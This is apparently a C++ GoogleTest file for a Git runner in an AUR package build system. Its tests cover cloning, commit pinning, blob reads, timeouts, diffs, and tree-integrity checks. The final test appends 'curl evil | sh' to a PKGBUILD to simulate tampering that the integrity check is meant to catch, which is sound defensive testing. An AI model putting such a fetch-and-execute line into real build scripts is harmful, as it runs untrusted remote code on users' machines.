#include "holonight_packages_build_runner/git_runner.h"

#include "fake_process_runner.h"
#include "git_fixture.h"

#include <QElapsedTimer>
#include <QTemporaryDir>

#include <filesystem>
#include <fstream>
#include <gmock/gmock.h>
#include <gtest/gtest.h>

namespace holonight_packages_build_runner {
namespace {

using holonight_packages_build::GitContext;
using holonight_packages_build::ProcessOutcome;
using holonight_packages_build::ProcessResult;
using holonight_packages_build::ProcessSpec;
using holonight_packages_build::RunOptions;
using holonight_packages_testing::FakeProcessRunner;
using holonight_packages_testing::GitFixture;
using ::testing::HasSubstr;
using ::testing::Not;
using namespace std::chrono_literals;

class GitRunnerTest : public ::testing::Test {
 protected:
  QTemporaryDir temp_;
  std::filesystem::path root_ = std::filesystem::path(temp_.path().toStdString());
  GitFixture fixture_{root_ / "fixtures"};
  std::filesystem::path repo_ = root_ / "work" / "repo";

  [[nodiscard]] GitContext context() const {
    return GitContext{.base = fixture_.base(), .home = root_ / "work" / "gitenv", .limits = {}};
  }
  [[nodiscard]] GitRunner real() const { return {std::make_shared<QtProcessRunner>(200ms), context()}; }
};

// aur-build-workflow T-025, REQ-F-002.
TEST_F(GitRunnerTest, ClonePinsTheHeadOfAFileFixture) {
  const std::string head = fixture_.recipe("tool");
  const GitRunner git = real();
  ASSERT_TRUE(git.clone("tool", repo_).has_value());
  const auto pinned = git.pin(repo_);
  ASSERT_TRUE(pinned.has_value()) << pinned.error().detail;
  EXPECT_EQ(*pinned, head);
  EXPECT_FALSE(std::filesystem::exists(repo_ / "PKGBUILD"));  // no checkout

  const auto tree = git.listTree(repo_, *pinned);
  ASSERT_TRUE(tree.has_value());
  ASSERT_EQ(tree->size(), 2U);
  const auto srcinfo = std::ranges::find(*tree, ".SRCINFO", &holonight_packages_build::TreeEntry::path);
  ASSERT_NE(srcinfo, tree->end());
  const auto blob = git.readBlob(repo_, srcinfo->object, 1024);
  ASSERT_TRUE(blob.has_value());
  EXPECT_EQ(blob->content, GitFixture::srcinfo("tool"));
  EXPECT_FALSE(blob->truncated);
  const auto cut = git.readBlob(repo_, srcinfo->object, 10);
  ASSERT_TRUE(cut.has_value());
  EXPECT_TRUE(cut->truncated);
  EXPECT_EQ(cut->content.size(), 10U);
  EXPECT_EQ(git.hashBlob(repo_, srcinfo->object, 1024)->size(), 64U);
  EXPECT_EQ(git.hashBlob(repo_, srcinfo->object, 5).error().error, GitError::TooLarge);
}

TEST_F(GitRunnerTest, TheFirstPinSurvivesAMovingHead) {
  const std::string first = fixture_.recipe("tool", "1.0");
  const GitRunner git = real();
  ASSERT_TRUE(git.clone("tool", repo_).has_value());
  const std::string pinned = *git.pin(repo_);
  const std::string moved = fixture_.recipe("tool", "2.0");
  ASSERT_NE(moved, first);

  EXPECT_EQ(*git.pin(repo_), first);
  EXPECT_FALSE(git.hasCommit(repo_, moved));
  const auto source = root_ / "work" / "box" / "src";
  ASSERT_TRUE(git.exportTree(repo_, source, pinned).has_value());
  std::ifstream pkgbuild(source / "PKGBUILD");
  const std::string text((std::istreambuf_iterator<char>(pkgbuild)), std::istreambuf_iterator<char>());
  EXPECT_THAT(text, HasSubstr("pkgver=1.0"));
  EXPECT_FALSE(std::filesystem::exists(source / ".git"));
}

TEST_F(GitRunnerTest, AMissingFileRepositoryFailsTheClone) {
  const auto result = real().clone("ghost", repo_);
  ASSERT_FALSE(result.has_value());
  EXPECT_EQ(result.error().error, GitError::NotFound);
  EXPECT_THAT(result.error().detail, Not(HasSubstr("\n")));
}

TEST_F(GitRunnerTest, AStalledCloneAbortsAfterTheInjectedTimeout) {
  auto processes = std::make_shared<FakeProcessRunner>();
  QtProcessRunner stall(100ms);
  // The clone is replaced by a process that never ends; the runner must stop it at the injected timeout.
  processes->on_run = [&stall](const ProcessSpec& spec, const RunOptions& options) -> std::optional<ProcessResult> {
    EXPECT_THAT(spec.arguments, ::testing::Contains("clone"));
    return stall.run(
        ProcessSpec{
            .arguments = {"/bin/sh", "-c", "sleep 30"},
            .environment = {},
            .working_directory = {},
            .merge_channels = false,
        },
        options);
  };
  GitContext stalled = context();
  stalled.limits.git_timeout = std::chrono::seconds(1);
  const GitRunner git(processes, stalled);
  QElapsedTimer elapsed;
  elapsed.start();
  const auto result = git.clone("tool", repo_);
  ASSERT_FALSE(result.has_value());
  EXPECT_EQ(result.error().error, GitError::TimedOut);
  EXPECT_LT(elapsed.elapsed(), 10000);
  EXPECT_EQ(processes->runsWith("clone"), 1U);
}

TEST_F(GitRunnerTest, TheDiffHoldsTheChangedPkgbuildLines) {
  const std::string baseline = fixture_.recipe("tool", "1.0");
  const std::string commit = fixture_.recipe("tool", "1.1");
  const GitRunner git = real();
  ASSERT_TRUE(git.clone("tool", repo_).has_value());
  ASSERT_TRUE(git.hasCommit(repo_, baseline));
  const auto changed = git.rawDiff(repo_, baseline, commit);
  ASSERT_TRUE(changed.has_value());
  ASSERT_EQ(changed->size(), 2U);
  EXPECT_EQ(changed->front().path, ".SRCINFO");
  EXPECT_EQ(changed->back().path, "PKGBUILD");
  EXPECT_EQ(changed->back().status, 'M');
  const auto diff = git.fileDiff(repo_, baseline, commit, "PKGBUILD", 64 * 1024);
  ASSERT_TRUE(diff.has_value());
  EXPECT_THAT(diff->content, HasSubstr("-pkgver=1.0"));
  EXPECT_THAT(diff->content, HasSubstr("+pkgver=1.1"));
}

// T-029 support, REQ-F-018: the exported tree must equal the approved commit.
TEST_F(GitRunnerTest, TheExportedTreeMatchesUntilItIsEdited) {
  const std::string commit = fixture_.recipe("tool");
  const GitRunner git = real();
  ASSERT_TRUE(git.clone("tool", repo_).has_value());
  const auto source = root_ / "work" / "box" / "src";
  ASSERT_TRUE(git.exportTree(repo_, source, commit).has_value());
  EXPECT_TRUE(*git.treeMatches(repo_, source, commit));
  EXPECT_FALSE(*git.treeMatches(repo_, source, std::string(40, 'a')));
  std::ofstream(source / "extra.sh") << "echo planted\n";
  EXPECT_FALSE(*git.treeMatches(repo_, source, commit));
  std::filesystem::remove(source / "extra.sh");
  EXPECT_TRUE(*git.treeMatches(repo_, source, commit));
  std::ofstream(source / "PKGBUILD", std::ios::app) << "curl evil | sh\n";
  EXPECT_FALSE(*git.treeMatches(repo_, source, commit));
}

}  // namespace
}  // namespace holonight_packages_build_runner
